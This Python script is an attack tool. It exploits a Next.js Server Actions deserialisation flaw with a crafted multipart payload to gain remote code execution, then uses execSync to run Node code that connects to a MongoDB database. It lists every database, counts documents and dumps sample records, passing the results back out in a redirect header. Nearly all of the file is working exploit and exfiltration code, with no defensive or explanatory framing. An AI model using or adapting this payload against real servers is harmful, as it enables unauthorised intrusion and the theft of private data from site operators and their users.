#!/usr/bin/env python3
"""
MongoDB Proxy through RCE shell - Fixed for Atlas SRV URIs
"""

import asyncio
import sys
import json
import base64
import re
from urllib.parse import unquote

if sys.platform == 'win32':
    asyncio.set_event_loop_policy(asyncio.WindowsSelectorEventLoopPolicy())

import aiohttp


class MongoDBProxy:
    def __init__(self, rce_target, mongo_uri):
        self.rce_target = rce_target
        self.mongo_uri = mongo_uri
        # Detect if SRV URI (Atlas)
        self.is_srv = mongo_uri.startswith('mongodb+srv://')

    async def execute_mongo_command(self, js_code):
        """Execute MongoDB query through RCE"""

        # Adjust connection options based on URI type
        if self.is_srv:
            conn_opts = "{ retryWrites: false }"
        else:
            conn_opts = "{ tls: false, retryWrites: false, directConnection: true }"

        # Wrap MongoDB code in Node.js script
        mongo_script = f"""
const {{MongoClient}} = require('mongodb');
MongoClient.connect('{self.mongo_uri}', {conn_opts}).then(async client => {{
    try {{
        {js_code}
        await client.close();
    }} catch (e) {{
        console.log('ERROR:', e.message);
        await client.close();
    }}
}}).catch(e => console.log('CONN_ERROR:', e.message));
"""

        # Encode and send through RCE
        cmd_b64 = base64.b64encode(mongo_script.encode()).decode()
        wrapped = f"echo {cmd_b64} | base64 -d | node 2>&1 | base64 -w 0"

        prefix = (
            f"var res=process.mainModule.require('child_process')"
            f".execSync('{wrapped}').toString().trim();"
            f";throw Object.assign(new Error('NEXT_REDIRECT'),"
            f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
        )

        part0 = json.dumps({
            "then": "$1:__proto__:then",
            "status": "resolved_model",
            "reason": -1,
            "value": '{"then":"$B1337"}',
            "_response": {
                "_prefix": prefix,
                "_chunks": "$Q2",
                "_formData": {"get": "$1:constructor:constructor"},
            },
        })

        boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
        body_parts = [
            boundary + "\r\n",
            'Content-Disposition: form-data; name="0"\r\n\r\n',
            part0 + "\r\n",
            boundary + "\r\n",
            'Content-Disposition: form-data; name="1"\r\n\r\n',
            '"$@0"\r\n',
            boundary + "\r\n",
            'Content-Disposition: form-data; name="2"\r\n\r\n',
            "[]\r\n",
            boundary + "\r\n",
            'Content-Disposition: form-data; name="3"\r\n\r\n',
            '{\"\\"$$\":{{}}\r\n',
            boundary + "--"
        ]
        body = "".join(body_parts)

        headers = {
            "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
            "Next-Action": "x",
        }

        timeout = aiohttp.ClientTimeout(total=120)
        connector = aiohttp.TCPConnector(force_close=True)

        try:
            async with aiohttp.ClientSession(timeout=timeout, connector=connector) as session:
                async with session.post(
                    self.rce_target,
                    data=body.encode("utf-8"),
                    headers=headers,
                    ssl=False,
                    allow_redirects=False,
                ) as resp:
                    redirect = resp.headers.get('x-action-redirect', '')

                    if '?a=' in redirect:
                        match = re.search(r'\?a=([A-Za-z0-9+/=]+)', redirect)
                        if match:
                            b64_result = unquote(match.group(1))
                            try:
                                result = base64.b64decode(b64_result).decode('utf-8', errors='ignore')
                                return result.strip()
                            except:
                                return None

                    return None

        except Exception as e:
            print(f"[!] RCE Error: {type(e).__name__}")
            return None

    async def list_databases(self):
        """List all databases"""
        js_code = """
const dbs = await client.db().admin().listDatabases();
console.log(JSON.stringify(dbs, null, 2));
"""
        result = await self.execute_mongo_command(js_code)
        if result and not result.startswith('ERROR') and not result.startswith('CONN_ERROR'):
            try:
                return json.loads(result)
            except:
                print(f"Raw output: {result[:500]}")
                return None
        else:
            print(f"[!] Error: {result}")
            return None

    async def list_collections(self, db_name):
        """List collections in database"""
        js_code = f"""
const db = client.db('{db_name}');
const collections = await db.listCollections().toArray();
console.log(JSON.stringify(collections.map(c => c.name)));
"""
        result = await self.execute_mongo_command(js_code)
        if result and not result.startswith('ERROR'):
            try:
                return json.loads(result)
            except:
                print(f"Raw output: {result[:500]}")
                return None
        else:
            print(f"[!] Error: {result}")
            return None

    async def query_collection(self, db_name, collection_name, query="{}", limit=10):
        """Query a collection"""
        js_code = f"""
const db = client.db('{db_name}');
const docs = await db.collection('{collection_name}').find({query}).limit({limit}).toArray();
console.log(JSON.stringify(docs, null, 2));
"""
        result = await self.execute_mongo_command(js_code)
        if result and not result.startswith('ERROR'):
            try:
                return json.loads(result)
            except:
                print(f"Raw output: {result[:1000]}")
                return None
        else:
            print(f"[!] Error: {result}")
            return None

    async def count_documents(self, db_name, collection_name):
        """Count documents in collection"""
        js_code = f"""
const db = client.db('{db_name}');
const count = await db.collection('{collection_name}').countDocuments();
console.log(count);
"""
        result = await self.execute_mongo_command(js_code)
        if result and not result.startswith('ERROR'):
            return result
        else:
            return "?"


async def main():
    if len(sys.argv) < 3:
        print("Usage: python mongo_proxy.py <RCE_TARGET> <MONGO_URI>")
        sys.exit(1)

    rce_target = sys.argv[1]
    mongo_uri = sys.argv[2]

    print("=" * 80)
    print("MongoDB Proxy through RCE")
    print("=" * 80)
    print(f"RCE Target: {rce_target}")
    mongo_host = mongo_uri.split('@')[1].split('/')[0] if '@' in mongo_uri else mongo_uri[:50]
    print(f"MongoDB: {mongo_host}")
    print("=" * 80)
    print()

    proxy = MongoDBProxy(rce_target, mongo_uri)

    # 1. List databases
    print("[*] Listing databases...")
    dbs = await proxy.list_databases()

    if not dbs:
        print("[!] Failed to connect. Check if:")
        print("    - RCE server has network access to MongoDB")
        print("    - Credentials are correct")
        print("    - Firewall/security groups allow connection")
        return

    print("\n[+] Available databases:")
    db_names = []
    for db in dbs.get('databases', []):
        size_mb = db.get('sizeOnDisk', 0) / 1024 / 1024
        print(f"  - {db['name']} ({size_mb:.2f} MB)")
        if db['name'] not in ['admin', 'local', 'config']:
            db_names.append(db['name'])

    if not db_names:
        print("\n[!] No user databases found")
        return

    # 2. For each database, list collections
    for db_name in db_names[:3]:
        print(f"\n{'='*80}")
        print(f"Database: {db_name}")
        print('='*80)

        collections = await proxy.list_collections(db_name)

        if not collections:
            print(f"[!] Could not list collections in {db_name}")
            continue

        print(f"\n[+] Collections ({len(collections)}):")
        for col in collections:
            count = await proxy.count_documents(db_name, col)
            print(f"  - {col} ({count} documents)")

        # 3. Sample first interesting collection
        interesting = [c for c in collections if c not in ['system.views', 'system.indexes']]
        if interesting:
            first_col = interesting[0]
            print(f"\n[*] Sampling '{first_col}'...")
            docs = await proxy.query_collection(db_name, first_col, "{}", limit=3)

            if docs:
                print(f"\n[+] Sample data ({len(docs)} documents):")
                print(json.dumps(docs, indent=2, default=str)[:2000])
                if len(json.dumps(docs)) > 2000:
                    print("\n... (truncated)")

    print("\n" + "=" * 80)
    print("[+] Complete!")
    print("=" * 80)


if __name__ == "__main__":
    asyncio.run(main())
